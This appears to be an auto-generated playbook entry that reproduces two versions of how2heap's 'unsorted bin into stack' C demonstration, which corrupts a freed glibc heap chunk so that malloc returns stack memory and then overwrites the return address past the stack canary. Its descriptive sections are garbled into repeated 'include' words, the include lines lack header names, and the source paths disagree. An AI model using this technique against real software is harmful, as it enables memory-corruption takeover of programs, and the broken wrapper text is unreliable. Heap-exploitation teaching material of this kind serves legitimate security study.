# unsorted bin into stack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F8187759338B1DA6`
> Repository: shellphish/how2heap
> Original path: glibc_2.23/unsorted_bin_into_stack.c
> Source: https://github.com/shellphish/how2heap/blob/0205b88e1da730f582de259f59638b10da4956e7/glibc_2.23/unsorted_bin_into_stack.c
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

include  include  include  include  include

## Concept

include  include  include  include  include

## Objective

Use the documented unsorted bin into stack script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- unsorted bin into stack
- miscellaneous

## Phases

### analysis: Review the documented script

include  include  include  include  include

**Expected:** The script's inputs and assumptions match the target.

### exploitation: unsorted bin into stack

Run the documented unsorted bin into stack script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 

void jackpot(){ printf("Nice jump d00d\n"); exit(0); }

int main() {
	intptr_t stack_buffer[4] = {0};

	printf("Allocating the victim chunk\n");
	intptr_t* victim = malloc(0x100);

	printf("Allocating another chunk to avoid consolidating the top chunk with the small one during the free()\n");
	intptr_t* p1 = malloc(0x100);

	printf("Freeing the chunk %p, it will be inserted in the unsorted bin\n", victim);
	free(victim);

	printf("Create a fake chunk on the stack");
	printf("Set size for next allocation and the bk pointer to any writable address");
	stack_buffer[1] = 0x100 + 0x10;
	stack_buffer[3] = (intptr_t)stack_buffer;

	//------------VULNERABILITY-----------
	printf("Now emulating a vulnerability that can overwrite the victim->size and victim->bk pointer\n");
	printf("Size should be different from the next request size to return fake_chunk and need to pass the check 2*SIZE_SZ (> 16 on x64) && system_mem\n");
	victim[-1] = 32;
	victim[1] = (intptr_t)stack_buffer; // victim->bk is pointing to stack
	//------------------------------------

	printf("Now next malloc will return the region of our fake chunk: %p\n", &stack_buffer[2]);
	char *p2 = malloc(0x100);
	printf("malloc(0x100): %p\n", p2);

	intptr_t sc = (intptr_t)jackpot; // Emulating our in-memory shellcode
	memcpy((p2+40), &sc, 8); // This bypasses stack-smash detection since it jumps over the canary

	assert((long)__builtin_return_address(0) == (long)jackpot);
}
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: unsorted bin into stack

Run the documented unsorted bin into stack script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 

void jackpot(){ printf("Nice jump d00d\n"); exit(0); }

int main() {
	setbuf(stdout, NULL);
	intptr_t stack_buffer[4] = {0};

	printf("This technique only works with disabled tcache-option for glibc or the size of the victim chunk is larger than 0x408, see build_glibc.sh for build instructions.\n");

	printf("Allocating the victim chunk\n");
	intptr_t* victim = malloc(0x410);

	printf("Allocating another chunk to avoid consolidating the top chunk with the small one during the free()\n");
	intptr_t* p1 = malloc(0x410);

	printf("Freeing the chunk %p, it will be inserted in the unsorted bin\n", victim);
	free(victim);

	printf("Create a fake chunk on the stack");
	printf("Set size for next allocation and the bk pointer to any writable address");
	stack_buffer[1] = 0x410 + 0x10;
	stack_buffer[3] = (intptr_t)stack_buffer;

	//------------VULNERABILITY-----------
	printf("Now emulating a vulnerability that can overwrite the victim->size and victim->bk pointer\n");
	printf("Size should be different from the next request size to return fake_chunk and need to pass the check 2*SIZE_SZ (> 16 on x64) && system_mem\n");
	victim[-1] = 0x30;
	victim[1] = (intptr_t)stack_buffer; // victim->bk is pointing to stack
	//------------------------------------

	printf("Now next malloc will return the region of our fake chunk: %p\n", &stack_buffer[2]);
	char *p2 = malloc(0x410);
	printf("malloc(0x410): %p\n", p2);

	intptr_t sc = (intptr_t)jackpot; // Emulating our in-memory shellcode
	memcpy((p2+40), &sc, 8); // This bypasses stack-smash detection since it jumps over the canary

	assert((long)__builtin_return_address(0) == (long)jackpot);
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `shellphish/how2heap`
- Path: `glibc_2.23/unsorted_bin_into_stack.c`
- Commit: `0205b88e1da730f582de259f59638b10da4956e7`
- URL: https://github.com/shellphish/how2heap/blob/0205b88e1da730f582de259f59638b10da4956e7/glibc_2.23/unsorted_bin_into_stack.c
- Source: https://github.com/shellphish/how2heap/blob/0205b88e1da730f582de259f59638b10da4956e7/glibc_2.27/unsorted_bin_into_stack.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
